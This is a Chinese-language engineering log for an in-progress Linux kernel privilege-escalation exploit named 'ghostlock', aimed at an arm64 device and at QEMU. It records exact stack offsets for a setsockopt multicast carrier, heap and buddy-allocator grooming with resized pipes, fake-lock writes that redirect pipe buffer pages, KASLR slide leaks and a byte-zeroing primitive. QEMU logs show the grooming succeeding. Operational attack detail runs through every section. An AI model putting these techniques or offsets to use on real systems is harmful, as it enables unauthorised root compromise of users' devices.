  设备 D_carrier=0x6d0、D_waiter=0x1f0 ⇒ 需要 **GL_WAITER_OFF=0x4e0**。
- **新阻塞**：设备 erec payload 长度固定 0x508，waiter 字段到 0x4e0+0x58=0x538 > 0x508 ⇒
  task/lock/prio 落在拷贝范围外，捕获不可行（写原语或可只靠 tree_entry，待论证）。
- E 载体判据已写成公式（D_c∈[0x1f0, 0x1f0+L−0x58], L≥0x58）；已排除 zrhung/memcheck/fdleak/
  ip_mc_msfilter/do_ip_setsockopt 的现有栈拷贝（太浅/太短/走堆）。E 继续搜。
详见 work/diag/GEOMETRY-DEVICE-2026-12-14.md §5-7。

## 10:15 **E 载体找到（静态、指令级验证）**：setsockopt MCAST_*_SOURCE_GROUP

- 判据/扫描器/候选表见 `work/diag/E-CARRIER-CANDIDATES.md`；扫描器 `work/diag/ecarrier/scan.py`
  （全镜像单遍解码 + 帧/调用图 BFS；已知链校验通过，ioctl 类 D_c 偏浅需复核）。
- **设备链**：SyS_setsockopt.cfi 0x60 → sock_setsockopt.cfi 0x80 → ip_setsockopt.cfi 0x30 →
  do_ip_setsockopt 0x1b0 → `copy_from_user(dst=sp+0x38, n=0x108)`。
  分支由跳转表 @0xffffff800a35147c 解出 = optname **43/44/46/47**
  = MCAST_{BLOCK,UNBLOCK,JOIN,LEAVE}_{SOURCE_,}GROUP；源码 `ip_sockglue.c:1060`
  `if (optlen != sizeof(struct group_source_req)) ...; copy_from_user(&greqs, optval, sizeof(greqs))`，
  sizeof = 264 = 0x108 ✓。
- ⇒ D_c = 0x288，`GL_WAITER_OFF(device) = 0x98`、`GL_CARRIER_LEN = 0x108`；
  waiter 字段末端 0x98+0x58 = 0xf0 ≤ 0x108（余 0x18）。
- 用户态可行：`socket(AF_INET, SOCK_DGRAM, 0)` + `setsockopt(fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, buf, 0x108)`
  ——uid 2000 自建 socket，不需要任何 device node；copy 后仅按整数读 group/source，无效走 EINVAL，无解引用。
- 下一步：接进 exploit + 算 QEMU 自身 mcast 几何做机制验证，再两段 groom 端到端。

## 10:30 mcast 载体接入 + QEMU 几何结论

- `glstage.c` 已加 carrier 抽象（`GL_CARRIER_MCAST` → socket+setsockopt MCAST_JOIN_SOURCE_GROUP，
  payload 0x108、GL_WAITER_OFF=0x98）【**已被 M1 订正：设备载体真实值为 0x58，
  该条为 20:15 历史记录**】，四个设备目标已切换；设备二进制 sha256
  `cd036c2f88da70aab237e39d0ab04c936ae08e4ec1220926e0a36c4565d6bb1e`。
- QEMU 静态几何：`0x50+0x90+0x30+0x180−0x70 = 0x220`，QEMU D_W=0x2d0 ⇒
  **mcast 在 QEMU 上物理上够不到 waiter，端到端验证不可能**（不是实现问题）。
  QEMU 上设备形态验证继续用 erec 载体（与 carrier 选择解耦）。
- 链帧账的 GDB 实测（`work/diag/mcarr.gdb`/`mcarr_probe`）几次因 gdb batch/async 行为
  未拿到 Hit；下一步改成"setsockopt 后纯用户态自旋 + gdb find marker"，或接受
  "方法已由 erec 验证"而直接进入两段 groom 集成。

## 10:50 B 计划状态（两段 groom + bytezero）：未完成，已定位剩余工作

- **已有**：S1 groom + capture（QEMU 已验证 DRAIN-CAPTURE-OK/slide、A 组 PROOF）、
  `gl_bytezero` 后端（piperead BYTEZERO-OK 5/5）、`GL_DEVICE_CLEANUP`（bootid 恢复 + reboot/park）。
- **缺**：① 第二段 groom（S2）：本仓库 main 是单段 monolithic 流程（~2000 行），
  piperead 的 stage2 是"exec 第二阶段 + 关闭 stage1 fd"的独立设计，不能直接搬；
  需要在同进程里复用 leak+discard 流程得到第二个已知地址的 order-3 空闲块；
  ② `gl_bytezero_init()` 的接线（bufs=S2 或 S2+0x4000、pipe fd、256 条目、locks=S1 pairs、
  fake_task）与候选重试（`/proc/self/stat` 判据，已在 pid 清零前打开 fd）；
  ③ cleanup 与 bytezero 的 pair 预算核对（本轮已把 cleanup 从复用 locks[0] 改成
  `locks[GL_PAIR_COUNT-1]`，避免复用已消耗 pair 的 waiters 树）。
- 设备二进制更新：`exploit/build/ghostlock-dev-unix-nosym`
  sha256 `7a99f772174cebcff38d3fcda5381510beb8b95383347e694e178c350738c27c`。
- 下一步（B）：先写"S2 groom 原型"（单独工具，QEMU 上验证：second leak→discard→
  两条 1MiB pipe 占满两个 16K 对象→用 S1 的假锁+gl_write 重定向 buf[0].page→读 4095B
  得到 pipe ops→slide），确认 S2 可获得且不破坏 S1，再接进主流程。

## 11:05 S2 原型第一版 + 两个更正

- **GL_PAIR_COUNT 8→10**（cred 5 + bytezero 2 + cleanup 1 = 8，无余量；10 对占 0x400..0xE00，
  FT 0x1400 不冲突），已编译通过。
- **device-node 备选表更正（重要）**：扫描器把每个 `*_ioctl.cfi` 当 fops 入口，**低估 wrapper 帧**。
  按真实链重算（`D_c = 0x110 + frame(wrapper) + frame(handler) − b`）：
  - `/dev/tc`：tc_client_ioctl 帧 **0x180** + session 0xf0 ⇒ `D_c=0x378`、`off=0x188` ⇒ **不可行**；
  - `/dev/mtd*`：mtdchar_ioctl 帧 **0x180** ⇒ `D_c=0x398` ⇒ **不可行**；
  - `/dev/fb0`：fb_ioctl 帧 0x10 + do_fb_ioctl 0x120、b=0x38/L=0xa0 ⇒ `D_c=0x208`、`off=0x18`、
    **余量 0x28（比 mcast 0x10 大）** ⇒ 真机若 `/dev/fb0` 可 open，应换它；
  - dubai：`D_c=0x218, off=0x28, 余量 0x10`（与 mcast 同级）；blkdev：`D_c=0x228, off=0x38,
    余量 0x00` 贴边不可用。
  ⇒ 真机节点探测优先级：**/dev/fb0（余量 0x28）> dubai（0x10）**；tc/mtd 即使可开也**不要**用。
- **S2 原型模式**已加入（`--s2`/`GL_S2_MODE`）：groom 的 discard 之后不 spray，改为两条 1 MiB pipe
  的 `F_SETPIPE_SZ`（kcalloc(256,40)→kmalloc-16k order-3，两对象 = S2/S2+0x4000），打印
  `[s2] target block=...`、`[s2] S2-PIPES-ARMED`，随后永久 park（pipe 永不 close）。
- **发现 qemu-init 的 glargs 解析 bug**：最后一个 glarg 没有 NUL 终止（token 带 `\n`），
  导致 `argv[3] == "--s2\n"`，`strcmp` 失败。已在 exploit 侧用 `strncmp(argv[3],"--s2",4)` 兼容；
  harness 侧建议修 `scripts/qemu-init.c`（在 token 末尾写 0）。

## 17:40 Task 1（两进程 S2 落位）进展与证据

代码（`exploit/tools/ghostlock.c`，`GL_S2_INTEGRATION`）：
- `s2_spawn()`：在 **setresuid(2000) 之前** fork 一个 S2 groom 子进程（否则它读不到 root-only 的
  slab geometry，实测子进程 `read slab cache geometry: No such file or directory`），子进程在
  pipe 上等"go"字节；父进程完成 S1 groom+capture 后由 `s2_finish()` 放行它，子进程
  `exec /proc/self/exe --s2`（保持 root）→ 第二段 groom → 两条 1MiB pipe 的 F_SETPIPE_SZ
  → 通过**预先创建的 socketpair + SCM_RIGHTS** 把 S2 地址和 4 个 pipe fd 交回父进程 → 永久 park。
- 父进程：`gl_write(locks[7], S2, PG(S2))`、`gl_write(locks[8], S2+0x4000, PG(S2+0x4000))`
  重定向两候选的 `buf[0].page`，然后只读 pipe0 的 **4095/4096 字节**（留 1 字节在队列里，
  从而不触发 `anon_pipe_buf_release()` 对 slab 页的 put_page），用 `word0` 判定 pipe0 的
  bufs 在哪个候选；pipe1 保持"1 个满 warm buffer"状态，`gl_bytezero_seed(1)` 后作为字节写后端
  （与 piperead 的 bztest 初始状态一致）。
- `page_struct_for()` 现在真正实现（此前是返回 0 的 stub）：`PG = VMEMMAP | ((va & ~PAGE_OFFSET)>>6)`，
  常量 0xffffffc000000000 / 0xffffffbf00000000；arm64 KASLR 通过 memstart_addr 平移线性区而
  PAGE_OFFSET 不变，故该公式跨启动有效（QEMU 上 `pg1-pg0=0x100` 自检通过）。

QEMU 运行证据（都在 `work/logs/`）：
| 日志 | 结果 |
|---|---|
| `s2proto-r2.log` | 单独 `--s2`：`[s2] target block=0xfffffff0ed090000 ... S2-PIPES-ARMED`，无 panic（里程碑 1） |
| `s2v-r4.log` | 两进程：SCM_RIGHTS 交接成功（父收到 `S2=…, fds=49,50,51,52`），但 redirect 后 `read pipe0 word0=0x5353…` ⇒ VERIFY-FAIL |
| `s2v-r5.log` | 加 discard-guard 诊断（`pre=66 post=65 ok=1`，discard 成功），但 diagnostics 在 pipe 分配**之前**读 `/proc/slabinfo`,`/proc/buddyinfo` ⇒ 抢走了刚丢弃的 order-3 块 ⇒ redirect 仍 FAIL |
| `s2v-r6.log` | **诊断移到 pipe 分配之后**（main groom 的注释明确记录了这个陷阱）——本轮验证中 |

下一步：r6 若 VERIFY-OK → 接 FULL（Task 2）；若仍失败，候选假设见下一条（pipe 分配顺序/对象偏移）。

## 2026-12-14 19:20+ 接手工程师补记（CRITICAL：S2 不是 slab，没有 kmalloc-16k）

> 详细逐条记录见 `work/diag/progress-engineer.md`；这里只记会改变结论的事实。

**源码级核验（`build/Code_Opensource/kernel/`，设备 config 同）**：
- `include/linux/slab.h:240-247`：`CONFIG_SLUB` ⇒ `KMALLOC_SHIFT_HIGH = PAGE_SHIFT+1 = 13`
  ⇒ `KMALLOC_MAX_CACHE_SIZE = 8192`；`mm/slab_common.c:1106` 只建 3..13 号 cache
  ⇒ **最大 cache 是 kmalloc-8k，`kmalloc-16k` 从不注册**（设备 config 也是 `CONFIG_SLUB=y`、
  `# CONFIG_SLAB is not set`）。
- `fs/pipe.c:1116`：`F_SETPIPE_SZ` 的 bufs = `kcalloc(nr_pages, 40)`；1 MiB ⇒ 10240 B；
  2 MiB ⇒ 20480 B。
- `mm/slub.c:__kmalloc`：>8192 ⇒ `kmalloc_large()` ⇒ 页分配器；10240 B ⇒ **order-2**、
  20480 B ⇒ **order-3**。

**因此**：
1. 本文档 2026-12-14 17:40 与 11:05 两条里"`kcalloc(256,40)` ⇒ kmalloc-16k（order-3 slab，
   2×16 KiB 对象）"的说法**是错的**；`kmalloc16k_slabs()` 永远返回 -1，前任 C2 加的
   `S2-GUARD-FAIL(newslabs<=0)` 是**恒真死门**——`s2v-r12/r13` 的失败与"概率/设备缺 sysfs"无关。
2. 该守卫已删除（`exploit/tools/ghostlock.c`），改为"重定向 + `read(4095)` 读回自证"：
   `word0 == PG(cand)` 才算命中，命中哪个候选打印哪个。
3. **落位机制实测结论**（`s2v-r16.log`）：1 MiB/order-2 的 64 次 resize **0 命中**
   （order-2 请求先吃 pcp/order-2 链表，`order3free=150` 说明 order-3 链表根本没被碰）。
   改用**同阶**的 2 MiB/order-3（`kcalloc(512,40)=20480 B`，`get_order=3`）：
   刚丢弃的块在 order-3 链表头 ⇒ `pipe->bufs` 恰为 S2（单候选），与路线 B
   `bztest.c`（BYTEZERO-OK 5/5）的做法一致。2 MiB 是 root-only（`pipe-max-size` 1 MiB；
   超限需 `CAP_SYS_RESOURCE`）⇒ QEMU 的 `--s2` 子进程（fork 于 setresuid 之前）可用，
   **真机 uid 2000 会自动回退 1 MiB/order-2**（设备风险，未验证）。

## 2026-12-14 20:1x S2 落位终于跑通（QEMU，读回自证）

`work/logs/s2v-r18.log`（`ghostlock-scapq-s2v`，2700s）：

```
[s2] buddy before resize: order2=165 order3=132 order4=97 order5=60
[s2] resized 16/16 pipes to 4 MiB (order-4 bufs)
[s2] HIT cand0: pipe12 word0=0xffffffbfa5638400 == PG(0xffffffe958e10000)
[s2] VERDICT: S2-VERIFY-OK candidate0 bufs=0xffffffe958e10000 pipe=12 word0=PG(...)
[s2] bytezero arm rc=0 remaining=1
```

失败谱系（都是实测，别再复走）：1 MiB⇒order-2 64 次 0 命中（s2v-r16）；
2 MiB⇒order-3 64 次 0 命中（s2v-r17，buddy `order3 -65 / order4 +1` 说明块被向上合并成
order-4）；**4 MiB⇒order-4 命中**（第 13 条 pipe）。命中地址 = `S2 & ~0x8000`（64 KiB 基址），
与 `fs/pipe.c` 的 `kcalloc(1024,40)=40960B ⇒ get_order=4` 一致。
**设备侧硬阻塞**：4 MiB 需要 `pipe-max-size ≥ 4 MiB`（uid 2000 无 `CAP_SYS_RESOURCE`，只有 1 MiB）
⇒ 设备 S2 不可达；代码已改成设备构建编译期 fail-closed（不盲写）。详见
`work/diag/progress-engineer.md` 与 `DEVICE-RUN-PLAN-A.md` §0.6/§0.7。
